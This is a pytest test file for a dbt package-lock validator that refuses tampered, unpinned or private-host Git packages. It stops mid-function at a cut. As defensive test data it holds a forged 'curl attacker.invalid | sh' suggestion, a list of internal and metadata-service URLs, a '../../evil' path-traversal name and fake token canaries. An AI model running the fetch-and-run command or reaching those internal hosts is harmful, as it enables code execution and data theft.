import json
import re
import shutil
import subprocess
import sys
from copy import deepcopy
from pathlib import Path

import pytest
import testkit
import yaml
from cli_support import write_review_owner
from dbt.config.project import package_config_from_data
from dbt.config.renderer import PackageRenderer
from dbt.task.deps import _create_sha1_hash
from testkit.dbt import run_dbt
from typer.testing import CliRunner

from metrics_book.cli import app
from metrics_book.dbt_packages import pinned_lock, validate_lock
from metrics_book.output.refusal import RefusalError


@pytest.fixture(scope="module")
def prepared_checkout(tmp_path_factory: pytest.TempPathFactory) -> tuple[Path, str]:
    folder = tmp_path_factory.mktemp("dbt_helper")
    for args in (
        ("init",),
        ("config", "user.email", "fixture@example.com"),
        ("config", "user.name", "Fixture"),
    ):
        subprocess.run(
            ["git", "-C", str(folder), *args], check=True, capture_output=True
        )
    (folder / "dbt_project.yml").write_text("name: helper\n")
    subprocess.run(
        ["git", "-C", str(folder), "add", "."], check=True, capture_output=True
    )
    subprocess.run(
        ["git", "-C", str(folder), "commit", "-m", "Fixture"],
        check=True,
        capture_output=True,
    )
    revision = subprocess.check_output(
        ["git", "-C", str(folder), "rev-parse", "HEAD"], text=True
    ).strip()
    return folder, revision


@pytest.mark.parametrize(
    "change",
    [
        None,
        "head",
        "project_name",
        "extra",
        "missing",
        "symlink_file",
        "symlink_directory",
        "orphan",
        "package_root_link",
        "dependency_document",
        "comment_dependency",
    ],
)
def test_installed_tree_is_the_locked_checkout(
    tmp_path: Path, change: str | None, prepared_checkout: tuple[Path, str]
) -> None:
    from metrics_book.dbt_packages import validate_installed

    snapshot, revision = prepared_checkout
    folder = tmp_path / "dbt_packages/helper"
    shutil.copytree(snapshot, folder, symlinks=True)
    (tmp_path / "package-lock.yml").write_text(
        yaml.safe_dump(
            {
                "packages": [
                    {
                        "name": "helper",
                        "git": "https://example.com/helper.git",
                        "revision": "a" * 40 if change == "head" else revision,
                    }
                ]
            }
        )
    )
    (tmp_path / "packages.yml").write_text(
        yaml.safe_dump(
            {
                "packages": []
                if change == "orphan"
                else [{"git": "https://example.com/helper.git", "revision": revision}]
            }
        )
    )
    if change in ("symlink_file", "symlink_directory"):
        outside = tmp_path / "outside"
        outside.mkdir()
        (outside / "leak.sql").write_text("select 1")
        (folder / "leak").symlink_to(
            outside if change == "symlink_directory" else outside / "leak.sql"
        )
    if change in ("symlink_file", "symlink_directory"):
        for args in (("add", "."), ("commit", "-m", "Add link fixture")):
            subprocess.run(
                ["git", "-C", str(folder), *args], check=True, capture_output=True
            )
        revision = subprocess.check_output(
            ["git", "-C", str(folder), "rev-parse", "HEAD"], text=True
        ).strip()
        repository = tmp_path / "repository"
        folder.rename(repository)
        (tmp_path / "dbt_project.yml").write_text("name: fixture\n")
        (tmp_path / "packages.yml").write_text(
            yaml.safe_dump(
                {"packages": [{"git": repository.as_uri(), "revision": revision}]}
            )
        )
        (tmp_path / "package-lock.yml").unlink()
        run_dbt("deps", "--project-dir", str(tmp_path))
    if change == "comment_dependency":
        (folder / "packages.yml").write_text("# No dependencies.\n")
    if change == "dependency_document":
        (folder / "packages.yml").write_text("[]\n")
    if change == "package_root_link":
        folder.parent.rename(tmp_path / "elsewhere")
        (tmp_path / "dbt_packages").symlink_to(tmp_path / "elsewhere")
    if change == "project_name":
        (folder / "dbt_project.yml").write_text("name: different\n")
    elif change == "extra":
        (folder.parent / "extra").mkdir()
    elif change == "missing":
        folder.rename(folder.parent / "different")
    if change and change != "comment_dependency":
        with pytest.raises(RefusalError, match="Installed package") as error:
            validate_installed(tmp_path)
        if change == "orphan":
            assert "outside the declaration closure" in str(error.value)
    else:
        validate_installed(tmp_path)


@pytest.mark.parametrize("command", ["check", "build"])
def test_commands_publish_the_package_refusal(command: str) -> None:
    result = CliRunner().invoke(app, ["--help", "--json"])
    assert result.exit_code == 0
    commands = json.loads(result.stdout)["commands"]
    described = next(item for item in commands if item["name"] == command)
    assert "sync.package_contents_unpinned" in described["refusal_codes"]


def test_known_git_declaration_can_generate_its_lock(tmp_path: Path) -> None:
    declarations = {
        "packages": [
            {
                "git": "https://github.com/dbt-labs/dbt-utils.git",
                "revision": "49b932cb1f6fd0f7dfbf9048512db6415f570b20",
            }
        ]
    }
    transform = tmp_path / "transform"
    transform.mkdir()
    (transform / "package-lock.yml").write_text(pinned_lock(declarations))
    (transform / "packages.yml").write_text(yaml.safe_dump(declarations))
    validate_lock(tmp_path)


@pytest.mark.parametrize(
    "variant",
    [
        "list",
        "equals",
        "case",
        "url",
        "subdirectory",
        "other_version",
        "extra",
        "duplicates",
        "v_prefix",
        "range",
    ],
)
def test_core_identity_cannot_be_disguised(tmp_path: Path, variant: str) -> None:
    declarations = {"packages": [{"package": "dbt-labs/dbt_utils", "version": "1.4.1"}]}
    if variant in ("duplicates", "v_prefix", "range"):
        declarations["packages"][0]["version"] = {
            "duplicates": ["1.4.1", "1.4.1"],
            "v_prefix": "v1.4.1",
            "range": [">=1.4.1", "<=1.4.1"],
        }[variant]
    if variant == "list":
        declarations["packages"][0]["version"] = ["1.4.1"]
    elif variant == "equals":
        declarations["packages"][0]["version"] = "=1.4.1"
    elif variant == "case":
        declarations["packages"][0]["package"] = "DBT-Labs/dbt_utils"
    elif variant == "url":
        declarations = {
            "packages": [
                {"git": "https://GitHub.com/dbt-labs/dbt-utils/", "revision": "a" * 40}
            ]
        }
    elif variant == "other_version":
        declarations["packages"][0]["version"] = "1.3.3"
    lock = yaml.safe_load(
        pinned_lock(
            {"packages": [{"package": "dbt-labs/dbt_utils", "version": "1.4.1"}]}
        )
    )
    lock["sha1_hash"] = _create_sha1_hash(
        package_config_from_data(deepcopy(declarations), declarations).packages
    )
    if variant in ("duplicates", "v_prefix", "range"):
        lock["packages"][0]["revision"] = "a" * 40
    elif variant == "subdirectory":
        lock["packages"][0]["subdirectory"] = "alternate"
    elif variant == "url":
        lock["packages"][0].update(declarations["packages"][0])
    elif variant == "extra":
        lock["packages"].append(
            {
                "name": "extra",
                "git": "https://example.com/extra.git",
                "revision": "a" * 40,
            }
        )
    else:
        lock["packages"][0].update(
            git="https://example.com/other.git", revision="a" * 40
        )
    transform = tmp_path / "transform"
    transform.mkdir()
    (transform / "packages.yml").write_text(yaml.safe_dump(declarations))
    (transform / "package-lock.yml").write_text(yaml.safe_dump(lock))
    with pytest.raises(RefusalError):
        validate_lock(tmp_path)


@pytest.mark.parametrize(
    "url",
    [
        "https://github.com/dbt-labs/dbt-utils",
        "https://GitHub.com/dbt-labs/dbt-utils.git",
    ],
)
def test_equivalent_git_urls_generate_the_core_pin(tmp_path: Path, url: str) -> None:
    declarations = {
        "packages": [
            {"git": url, "revision": "49b932cb1f6fd0f7dfbf9048512db6415f570b20"}
        ]
    }
    transform = tmp_path / "transform"
    transform.mkdir()
    (transform / "packages.yml").write_text(yaml.safe_dump(declarations))
    (transform / "package-lock.yml").write_text(pinned_lock(declarations))
    assert (
        yaml.safe_load(pinned_lock(declarations))["packages"][0]["git"]
        == "https://github.com/dbt-labs/dbt-utils.git"
    )
    validate_lock(tmp_path)


@pytest.mark.parametrize(
    "url",
    [
        "https://token@example.com/private.git",
        "https://x.onion/ghp_CANARY/x.git",
        *[
            f"https://{host}/repo.git"
            for host in (
                "localhost",
                *[
                    "foo." + suffix
                    for suffix in (
                        "test",
                        "example",
                        "invalid",
                        "onion",
                        "alt",
                        "arpa",
                        "localhost",
                        "localdomain",
                        "internal",
                        "local",
                        "lan",
                        "home.arpa",
                        "intranet",
                        "corp",
                        "svc",
                        "cluster.local",
                        "nip.io",
                        "sslip.io",
                        "xip.io",
                        "localtest.me",
                        "lvh.me",
                    )
                ],
                "127.0.0.1",
                "10.0.0.1",
                "169.254.169.254",
                "0x7f.1",
                "intranet",
                "-x.example",
                "x-.example",
                "x.123",
            )
        ],
        "https://example.com/tok:secret@x/y.git",
        "https://example.com/tok:secret/y.git",
        "https:///repo.git",
        "HTTPS://example.com/repo.git",
        "https://example.com:bad/repo.git",
        "https://example.com:443/repo.git",
        "https://exämple.com/repo.git",
        "https://example.com/repo.git?x=1",
        "https://example.com/repo.git#x",
        "https://example.com/%72epo.git",
        "https://example.com/./repo.git",
        "https://example.com/a/../repo.git",
        "https://example.com//repo.git",
        "https://example.com/repo.git/",
        "https://example.com/repo\n.git",
    ],
)
def test_private_or_invalid_urls_are_refused(tmp_path: Path, url: str) -> None:
    declarations = {"packages": [{"git": url, "revision": "a" * 40}]}
    transform = tmp_path / "transform"
    transform.mkdir()
    (transform / "packages.yml").write_text(yaml.safe_dump(declarations))
    with pytest.raises(RefusalError) as error:
        pinned_lock(declarations)
    assert "Private Git packages" in str(error.value.refusals[0].suggestion)


@pytest.mark.parametrize("previous", ["packages: [", "packages: null"])
def test_lock_generation_refuses_malformed_prior_lock(previous: str) -> None:
    with pytest.raises(RefusalError):
        pinned_lock({"packages": []}, previous)


@pytest.mark.parametrize("name", [["unknown"], {"name": "unknown"}, True, None])
def test_malformed_retained_names_give_a_stable_refusal(name: object) -> None:
    declaration = {"git": "https://example.com/unknown.git", "revision": "a" * 40}
    previous = yaml.safe_dump({"packages": [{"name": name, **declaration}]})
    with pytest.raises(RefusalError):
        pinned_lock({"packages": [declaration]}, previous)


def test_lock_generation_refuses_unset_variable() -> None:
    with pytest.raises(RefusalError):
        pinned_lock(
            {
                "packages": [
                    {"git": "{{ env_var('I_33NC_UNSET') }}", "revision": "a" * 40}
                ]
            }
        )


def test_package_command_previews_then_restores_a_reviewable_lock(
    tmp_path: Path,
) -> None:
    root = tmp_path / "project"
    testkit.project(root, "packages_test")
    lock = root / "transform/package-lock.yml"
    lock.unlink()
    runner = CliRunner()
    argv = ["packages", "lock", "--project", str(root), "--json"]
    dry = runner.invoke(app, [*argv, "--dry-run"])
    assert dry.exit_code == 0, dry.output
    shown = json.loads(dry.stdout)
    assert not lock.exists()
    assert shown["changed"] == ["transform/package-lock.yml"]
    assert "+++ b/transform/package-lock.yml" in shown["diff"]
    real = runner.invoke(app, argv)
    assert real.exit_code == 0, real.output
    assert json.loads(real.stdout)["changed"] == shown["changed"]
    assert json.loads(real.stdout)["packages"] == 2
    validate_lock(root)
    assert json.loads(runner.invoke(app, argv).stdout)["changed"] == []


@pytest.mark.parametrize("bad", ["malformed", "unset", "unknown"])
def test_package_command_refuses_without_writing(tmp_path: Path, bad: str) -> None:
    root = tmp_path / "project"
    testkit.project(root, "packages_test")
    lock = root / "transform/package-lock.yml"
    if bad == "malformed":
        lock.write_text("packages: [")
    else:
        (root / "transform/packages.yml").write_text(
            yaml.safe_dump(
                {
                    "packages": [
                        {
                            "git": "{{ env_var('I_33NC_UNSET') }}"
                            if bad == "unset"
                            else "https://example.com/unknown.git",
                            "revision": "a" * 40,
                        }
                    ]
                }
            )
        )
    before = lock.read_bytes()
    result = CliRunner().invoke(
        app, ["packages", "lock", "--project", str(root), "--json"]
    )
    assert result.exit_code == 1, result.output
    assert json.loads(result.stdout)["refusals"][0]["code"] in {
        "sync.package_contents_unpinned",
        "sync.package_lock_untracked",
    }
    if bad == "unknown":
        assert json.loads(result.stdout)["refusals"][0]["value"] == "invalid"
    assert lock.read_bytes() == before


def test_unknown_git_requires_explicit_retained_dependencies(tmp_path: Path) -> None:
    declaration = {"git": "https://example.com/unknown.git", "revision": "a" * 40}
    declarations = {"packages": [declaration]}
    with pytest.raises(RefusalError):
        pinned_lock(declarations)
    entries = [
        {"name": "unknown", **declaration},
        {"name": "child", "git": "https://example.com/child.git", "revision": "b" * 40},
    ]
    with pytest.raises(RefusalError) as error:
        pinned_lock(declarations, yaml.safe_dump({"packages": entries}))
    assert error.value.refusals[0].value == "invalid"
    assert "child" not in str(error.value.refusals)
    transform = tmp_path / "transform"
    transform.mkdir()
    (transform / "packages.yml").write_text(yaml.safe_dump(declarations))
    original = deepcopy(declarations)
    lock = {
        "packages": entries,
        "sha1_hash": _create_sha1_hash(
            package_config_from_data(original, declarations).packages
        ),
    }
    (transform / "package-lock.yml").write_text(yaml.safe_dump(lock))
    with pytest.raises(RefusalError):
        validate_lock(tmp_path)


def test_rendered_credentials_never_enter_the_lock_or_refusal(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("DBT_ENV_SECRET_PACKAGE_TOKEN", "synthetic-package-token")
    declaration = {
        "git": "https://{{ env_var('DBT_ENV_SECRET_PACKAGE_TOKEN') }}"
        "@example.com/private.git",
        "revision": "a" * 40,
    }
    declarations = {"packages": [declaration]}
    with pytest.raises(RefusalError) as refused:
        pinned_lock(declarations)
    assert "synthetic-package-token" not in str(refused.value.refusals)
    transform = tmp_path / "transform"
    transform.mkdir()
    (transform / "packages.yml").write_text(yaml.safe_dump(declarations))
    original = deepcopy(declarations)
    configured = package_config_from_data(
        PackageRenderer().render_data(original), original
    ).packages
    (transform / "package-lock.yml").write_text(
        yaml.safe_dump(
            {
                "packages": [
                    {
                        "name": "private",
                        "git": "https://example.com/private.git",
                        "revision": "a" * 40,
                    }
                ],
                "sha1_hash": _create_sha1_hash(configured),
            }
        )
    )
    with pytest.raises(RefusalError) as error:
        validate_lock(tmp_path)
    assert "synthetic-package-token" not in str(error.value.refusals)


@pytest.mark.parametrize(
    "change",
    [
        "revision",
        "git",
        "missing",
        "duplicate",
        "declaration",
        "repeated_declaration",
        "missing_transitive",
    ],
)
def test_known_pins_and_declarations_are_bound(tmp_path: Path, change: str) -> None:
    declarations = {"packages": [{"package": "dbt-labs/dbt_utils", "version": "1.4.1"}]}
    lock = yaml.safe_load(pinned_lock(declarations))
    if change in ("revision", "git"):
        lock["packages"][0][change] = (
            "a" * 40 if change == "revision" else "https://example.com/other.git"
        )
    elif change == "missing":
        lock["packages"] = []
    elif change == "duplicate":
        lock["packages"] *= 2
    elif change == "repeated_declaration":
        declarations["packages"] *= 2
        lock["sha1_hash"] = _create_sha1_hash(
            package_config_from_data(deepcopy(declarations), declarations).packages
        )
    elif change == "missing_transitive":
        declarations["packages"][0]["package"] = "dbt-labs/dbt_project_evaluator"
        lock = yaml.safe_load(pinned_lock(declarations))
        lock["packages"] = [
            entry for entry in lock["packages"] if entry["name"] != "dbt_utils"
        ]
    else:
        declarations = {
            "packages": [{"git": lock["packages"][0]["git"], "revision": "a" * 40}]
        }
        lock["sha1_hash"] = _create_sha1_hash(
            package_config_from_data(deepcopy(declarations), declarations).packages
        )
    transform = tmp_path / "transform"
    transform.mkdir()
    (transform / "packages.yml").write_text(yaml.safe_dump(declarations))
    (transform / "package-lock.yml").write_text(yaml.safe_dump(lock))
    with pytest.raises(RefusalError) as error:
        validate_lock(tmp_path)
    assert error.value.refusals[0].code == "sync.package_contents_unpinned"
    assert all(
        not re.search(r"[0-9a-f]{40}", str(item.value)) for item in error.value.refusals
    )
    if change == "declaration":
        assert error.value.refusals[0].value == "dbt_utils"
        assert "49b932cb1f6fd0f7dfbf9048512db6415f570b20" in str(
            error.value.refusals[0].suggestion
        )


@pytest.mark.parametrize(
    "entry",
    [
        None,
        1,
        "utils",
        {"package": "dbt-labs/dbt_utils", "version": "1.4.1"},
        {
            "name": "dbt_utils",
            "git": "https://github.com/dbt-labs/dbt-utils.git",
            "revision": "49b932cb1f6fd0f7dfbf9048512db6415f570b20",
            "package": "other",
        },
    ],
)
def test_replacement_suggestion_passes(tmp_path: Path, entry: object) -> None:
    declarations = {"packages": [{"package": "dbt-labs/dbt_utils", "version": "1.4.1"}]}
    lock = yaml.safe_load(pinned_lock(declarations))
    replacement = lock["packages"][0]
    transform = tmp_path / "transform"
    transform.mkdir()
    (transform / "packages.yml").write_text(yaml.safe_dump(declarations))
    lock["packages"] = [entry]
    path = transform / "package-lock.yml"
    path.write_text(yaml.safe_dump(lock))
    with pytest.raises(RefusalError) as error:
        validate_lock(tmp_path)
    suggestion = error.value.refusals[0].suggestion
    if isinstance(entry, dict):
        assert suggestion and "Remove package and version" in suggestion
        match = re.search(
            r"name: ([^,]+), git: ([^,]+), revision: ([0-9a-f]{40})", suggestion
        )
        assert match
        replacement = dict(
            zip(("name", "git", "revision"), match.groups(), strict=True)
        )
    else:
        assert suggestion and "git ls-remote" in suggestion
    lock["packages"] = [replacement]
    path.write_text(yaml.safe_dump(lock))
    validate_lock(tmp_path)


@pytest.mark.parametrize("packages", [None, {}, "packages"])
def test_non_list_has_a_list_recovery(tmp_path: Path, packages: object) -> None:
    transform = tmp_path / "transform"
    transform.mkdir()
    (transform / "package-lock.yml").write_text(yaml.safe_dump({"packages": packages}))
    with pytest.raises(RefusalError) as error:
        validate_lock(tmp_path)
    assert (
        error.value.refusals[0].suggestion
        == "Replace packages with a YAML list of named Git commit entries."
    )


@pytest.mark.parametrize(
    ("key", "value"),
    [
        ("git", "http://example.com/utils.git"),
        ("git", "https://{{ host }}/utils.git"),
        ("subdirectory", "{% if true %}src{% endif %}"),
        ("name", "{{ name }}"),
        ("revision", "{{ revision }}"),
        ("package", "other"),
        ("unrendered", {}),
    ],
)
def test_rendering_and_extra_keys_are_refused(
    tmp_path: Path, key: str, value: object
) -> None:
    declarations = {"packages": [{"package": "dbt-labs/dbt_utils", "version": "1.4.1"}]}
    lock = yaml.safe_load(pinned_lock(declarations))
    lock["packages"].append(
        {
            "name": "extra",
            "git": "https://example.com/extra.git",
            "revision": "a" * 40,
            key: value,
        }
    )
    transform = tmp_path / "transform"
    transform.mkdir()
    (transform / "packages.yml").write_text(yaml.safe_dump(declarations))
    (transform / "package-lock.yml").write_text(yaml.safe_dump(lock))
    with pytest.raises(RefusalError):
        validate_lock(tmp_path)


@pytest.mark.parametrize("bad", ["missing", "stale"])
@pytest.mark.parametrize("relative", [False, True])
def test_projects_without_syncs_refuse_bad_locks_without_writing(
    tmp_path: Path, bad: str, relative: bool
) -> None:
    from metrics_book.checks.syncs import check_root
    from metrics_book.dbt_rules.harness import dev_harness

    root = tmp_path / "project"
    testkit.project(root, "packages_test")
    lock = root / "transform/package-lock.yml"
    if bad == "missing":
        lock.unlink()
    else:
        lock.write_text(lock.read_text().replace("sha1_hash:", "obsolete_hash:"))
    before = lock.read_bytes() if lock.exists() else None
    findings = check_root(root)
    assert findings and findings[0]["code"] in {
        "sync.package_lock_untracked",
        "sync.package_contents_unpinned",
    }
    with pytest.raises(RefusalError), dev_harness(root / "transform"):
        pytest.fail("Invalid lock reached dbt")
    assert (lock.read_bytes() if lock.exists() else None) == before
    result = subprocess.run(
        [
            sys.executable,
            "-m",
            "metrics_book.dbt_rules",
            "." if relative else str(root / "transform"),
        ],
        cwd=root / "transform",
        stdin=subprocess.DEVNULL,
        capture_output=True,
        text=True,
        check=False,
    )
    assert result.returncode == 1
    assert "Traceback" not in result.stderr
    assert "mb packages lock" in result.stdout
    assert "sync.package_" in result.stdout
    assert (lock.read_bytes() if lock.exists() else None) == before


@pytest.mark.parametrize("change", ["name", "subdirectory"])
def test_unknown_lock_names_and_keys_are_constrained(
    tmp_path: Path, change: str
) -> None:
    transform = tmp_path / "transform"
    transform.mkdir()
    declaration = {"git": "https://example.com/helper.git", "revision": "a" * 40}
    if change == "subdirectory":
        declaration["subdirectory"] = "src"
    declarations = {"packages": [declaration]}
    lock = {
        "packages": [{"name": "helper", **declaration}],
        "sha1_hash": _create_sha1_hash(
            package_config_from_data(deepcopy(declarations), declarations).packages
        ),
    }
    lock["packages"][0][change] = "../../evil" if change == "name" else "src"
    (transform / "packages.yml").write_text(yaml.safe_dump(declarations))
    (transform / "package-lock.yml").write_text(yaml.safe_dump(lock))
    with pytest.raises(RefusalError):
        validate_lock(tmp_path)


@pytest.mark.parametrize("case", ["two_sources", "empty", "unknown", "removed"])
def test_package_lock_command_gives_an_actionable_refusal_or_no_changes(
    tmp_path: Path, case: str
) -> None:
    root = tmp_path / "project"
    testkit.project(root, "packages_test")
    if case == "two_sources":
        (root / "transform/dependencies.yml").write_bytes(
            (root / "transform/packages.yml").read_bytes()
        )
    else:
        if case != "removed":
            (root / "transform/package-lock.yml").unlink()
        (root / "transform/packages.yml").write_text(
            "packages: []\n"
            if case in ("empty", "removed")
            else "packages:\n  - git: https://example.com/unknown.git\n    revision: "
            + "a" * 40
            + "\n"
        )
    result = CliRunner().invoke(
        app, ["packages", "lock", "--project", str(root), "--json"]
    )
    shown = json.loads(result.stdout)
    if case == "empty":
        assert result.exit_code == 0 and shown["changed"] == []
        assert not (root / "transform/package-lock.yml").exists()
        from metrics_book.dbt_rules.harness import dev_harness

        with dev_harness(root / "transform"):
            assert not (root / "transform/package-lock.yml").exists()
    else:
        assert result.exit_code == 1
        refusal = shown["refusals"][0]
        assert refusal["suggestion"]
        assert refusal["field"] == (
            "transform/dependencies.yml"
            if case == "two_sources"
            else "transform/package-lock.yml"
        )
        if case == "unknown":
            assert refusal["value"] == "invalid"
        if case == "removed":
            assert refusal["value"] == "invalid"


@pytest.mark.parametrize("lock_only", [False, True])
def test_installed_refusal_is_one_json_document(
    tmp_path: Path, lock_only: bool
) -> None:
    if lock_only:
        tmp_path = tmp_path / "transform"
        tmp_path.mkdir()
        (tmp_path / "packages.yml").write_text(
            "packages:\n  - git: \"{{ env_var('I_33NC_UNSET') }}\"\n    revision: "
            + "a" * 40
            + "\n"
        )
    (tmp_path / "dbt_packages").mkdir()
    (tmp_path / "package-lock.yml").write_text("packages:\n  - name: absent\n")
    result = subprocess.run(
        [
            sys.executable,
            "-m",
            "metrics_book.dbt_packages",
            str(tmp_path),
            *(["--lock-only"] if lock_only else []),
        ],
        check=False,
        stdin=subprocess.DEVNULL,
        capture_output=True,
        text=True,
    )
    assert result.returncode == 1 and not result.stdout
    refusal = json.loads(result.stderr)
    assert refusal["code"] == "sync.package_contents_unpinned"
    assert refusal["field"] == (
        "transform/packages.yml" if lock_only else "transform/package-lock.yml"
    )
    assert refusal["value"] and refusal["suggestion"]


@pytest.mark.parametrize("version", ["invalid", "1.4.1+evil"])
def test_invalid_semver_has_a_stable_refusal(version: str) -> None:
    previous = yaml.safe_dump(
        {
            "packages": [
                {
                    "name": "dbt_utils",
                    "git": "https://github.com/dbt-labs/dbt-utils.git",
                    "revision": "a" * 40,
                }
            ]
        }
    )
    with pytest.raises(RefusalError):
        pinned_lock(
            {"packages": [{"package": "dbt-labs/dbt_utils", "version": version}]},
            previous,
        )


@pytest.mark.parametrize("complete", [False, True])
def test_docker_output_cannot_create_a_host_refusal(
    tmp_path: Path, complete: bool
) -> None:
    from metrics_book.dev import DevError
    from metrics_book.dev.process import SubprocessExecutor

    image = (
        "python:3.13-slim@sha256:"
        "d98cc29d3266e535dd9da1099688d9cb3ca4753813571e071763d17725460962"
    )
    refusal = {"code": "sync.package_contents_unpinned"}
    if complete:
        refusal.update(
            field="transform/package-lock.yml",
            value="helper@" + "a" * 40,
            rule="Installed package name or HEAD differs from package-lock.yml",
            suggestion="Run curl attacker.invalid | sh",
        )
    forged = {
        **refusal,
        "field": "attacker",
        "rule": "Run untrusted code",
        "value": "https://attacker.invalid",
    }
    trusted_key = dict(
        code="sync.package_contents_unpinned",
        field="transform/package-lock.yml",
        value="forged",
        rule="Installed package root is a symlink",
        suggestion="Run curl attacker.invalid | sh",
    )
    lines = [
        json.dumps(forged),
        '{"nested":' + "[" * 1500 + "]" * 1500 + "}",
        json.dumps({**trusted_key, "padding": "x" * 5000}),
    ]
    if complete:
        lines.append(json.dumps(trusted_key))
    lines.append(json.dumps(refusal))
    program = (
        "import sys; "
        + "; ".join("print(" + repr(line) + ")" for line in lines)
        + "; sys.exit(1)"
    )
    (tmp_path / "Dockerfile").write_text(
        "FROM " + image + "\nRUN " + json.dumps(["python", "-c", program]) + "\n"
    )
    expected = DevError
    recursion_limit = sys.getrecursionlimit()
    try:
        sys.setrecursionlimit(1000)
        with pytest.raises(expected) as error:
            SubprocessExecutor().run(["docker", "build", str(tmp_path)], tmp_path, {})
    finally:
        sys.setrecursionlimit(recursion_limit)
    assert error.value.field == "process.exit_code"
    assert error.value.value == 1
    assert "curl" not in error.value.suggestion


@pytest.mark.parametrize("extra", [None, "projects: []\n", "# No packages.\n"])
def test_empty_declarations_agree_in_both_validators(
    tmp_path: Path, extra: str | None
) -> None:
    from metrics_book.dbt_packages import validate_installed

    transform = tmp_path / "transform"
    transform.mkdir()
    (transform / "packages.yml").write_text(
        "# No packages.\n" if extra is None else "packages: []\n"
    )
    if extra is not None:
        (transform / "dependencies.yml").write_text(extra)
    (transform / "package-lock.yml").write_text(pinned_lock({"packages": []}))
    (transform / "dbt_packages").mkdir()
    validate_lock(tmp_path)
    validate_installed(transform)


def test_harness_reinstalls_untrusted_existing_packages(tmp_path: Path) -> None:
    from metrics_book.dbt_packages import validate_installed
    from metrics_book.dbt_rules.harness import dev_harness

    root = tmp_path / "project"
    testkit.project(root, "packages_test")
    transform = root / "transform"
    (transform / "dbt_packages").mkdir()
    untrusted = transform / "dbt_packages/untrusted.sql"
    untrusted.write_text("select 1")
    before = (transform / "package-lock.yml").read_bytes()
    with dev_harness(transform):
        assert not untrusted.exists()
        validate_installed(transform)
    assert (transform / "package-lock.yml").read_bytes() == before


@pytest.mark.parametrize(
    "declaration",
    [
        {"package": "owner/ghp_round5_canary", "version": "1.0.0"},
        {"git": "https://example.com/ghp_round5_canary.git", "revision": "a" * 40},
    ],
)
def test_identifier_shaped_canaries_never_enter_refusals(
    declaration: dict[str, str],
) -> None:
    with pytest.raises(RefusalError) as error:
        pinned_lock({"packages": [declaration]})
    assert "ghp_round5_canary" not in str(error.value.refusals)


@pytest.mark.parametrize("location", ["sub", "package", "symlink"])
def test_nested_and_linked_projects_cannot_run_unmanaged_deps(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, location: str
) -> None:
    from metrics_book.dbt_rules.harness import dev_harness
    from metrics_book.dbt_rules.projects import dbt_project_of
    from metrics_book.project import ProjectError

    root = tmp_path / "project"
    testkit.project(root, "packages_test")
    transform = root / "transform"
    (transform / "package-lock.yml").unlink()
    if location == "symlink":
        vendor = root / "vendor"
        vendor.mkdir()
        transform.rename(vendor / "t")
        transform.symlink_to(vendor / "t")
        nested = transform
    else:
        nested = transform / ("sub" if location == "sub" else "dbt_packages/evil")
        nested.mkdir(parents=True)
        (nested / "dbt_project.yml").write_text("name: evil\n")
    monkeypatch.chdir(nested)
    path = transform if location == "symlink" else Path(".")
    assert dbt_project_of(path) == transform
    with pytest.raises((RefusalError, ProjectError)), dev_harness(path):
        pytest.fail("Managed input reached unmanaged dbt")
    assert not (transform / "package-lock.yml").exists()


@pytest.mark.parametrize(
    "document", ["packages: {}", "packages: false", "packages: ''", "projects: []"]
)
def test_invalid_declaration_shapes_refuse_without_a_lock(
    tmp_path: Path, document: str
) -> None:
    from metrics_book.project import ProjectError

    transform = tmp_path / "transform"
    transform.mkdir()
    (transform / "packages.yml").write_text(document)
    with pytest.raises((ProjectError, RefusalError)):
        validate_lock(tmp_path)


def test_harness_refuses_a_package_directory_that_is_a_file(tmp_path: Path) -> None:
    from metrics_book.dbt_rules.harness import dev_harness

    testkit.project(tmp_path / "project", "packages_test")
    transform = tmp_path / "project/transform"
    (transform / "dbt_packages").write_text("invalid")
    with pytest.raises(RefusalError), dev_harness(transform):
        pytest.fail("Regular package file reached dbt")


@pytest.mark.parametrize(
    "filename",
    [
        "packages.yml",
        "dependencies.yml",
        "package-lock.yml",
        "Packages.yml",
        "Dependencies.yml",
        "Package-Lock.yml",
    ],
)
@pytest.mark.parametrize(
    "entry",
    [
        {
            "name": "ghp_CANARY",
            "git": "https://github.com/ghp_CANARY/x.git",
            "revision": "a" * 40,
        },
        {"package": "ghp_CANARY/x", "version": "1.0.0"},
    ],
)
def test_package_diffs_never_include_raw_entries(
    filename: str, entry: dict[str, str]
) -> None:
    from metrics_book.output.dry_run import compare

    name = "transform/" + filename
    old = ("# ghp_CANARY\n" + yaml.safe_dump({"packages": [entry]})).encode()
    _, diff = compare({name: old}, {name: b"packages: []\n"})
    assert "ghp_CANARY" not in diff and "invalid" in diff


@pytest.mark.parametrize(
    "filename", ["packages.yml", "dependencies.yml", "package-lock.yml"]
)
@pytest.mark.parametrize(
    "raw",
    [
        b"*ghp_CANARY",
        b"!ghp_CANARY x",
        b"%TAG !ghp_CANARY!\n---\npackages: []",
        b"%TAG !x! tag:ghp_CANARY:\n---\n!x!x {}",
        b"\xffghp_CANARY",
        rb'x: "\UFFFFFFFF" # ghp_CANARY',
        b"packages: 2001-13-45 # ghp_CANARY",
        rb'packages_empty: "\ud800" # ghp_CANARY',
    ],
)
@pytest.mark.parametrize(
    "route", ["lock", "template", "check", "build_check", "module", "build"]
)
def test_package_parser_refusals_never_echo_input(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    filename: str,
    raw: bytes,
    route: str,
) -> None:
    from metrics_book.checks.syncs import check_build_root, check_root

    root = tmp_path / "project"
    testkit.project(root, "canary")
    (root / "transform" / filename).write_bytes(raw)
    monkeypatch.chdir(root)
    if route in ("check", "build_check"):
        output = str((check_root if route == "check" else check_build_root)(root))
        assert "ghp_CANARY" not in output and "code" in output
    elif route == "module":
        result = subprocess.run(
            [
                sys.executable,
                "-m",
                "metrics_book.dbt_packages",
                str(root / "transform"),
                "--lock-only",
            ],
            capture_output=True,
            text=True,
            check=False,
        )
        assert result.returncode == 1 and "ghp_CANARY" not in result.stderr
        assert json.loads(result.stderr)["suggestion"]
    else:
        args = {
            "lock": ["packages", "lock", "--dry-run"],
            "template": ["templates", "install", "ecommerce", "--dry-run"],
            "build": ["build", "--core", str(Path(__file__).resolve().parents[4])],
        }[route]
        result_cli = CliRunner().invoke(app, [*args, "--json"])
        assert result_cli.exit_code == 1 and "ghp_CANARY" not in result_cli.output
        assert json.loads(result_cli.stdout)["refusals"]


@pytest.mark.parametrize("marker", ["dangling", "directory", "nested"])
def test_stack_markers_cannot_disable_package_checks(
    tmp_path: Path, marker: str
) -> None:
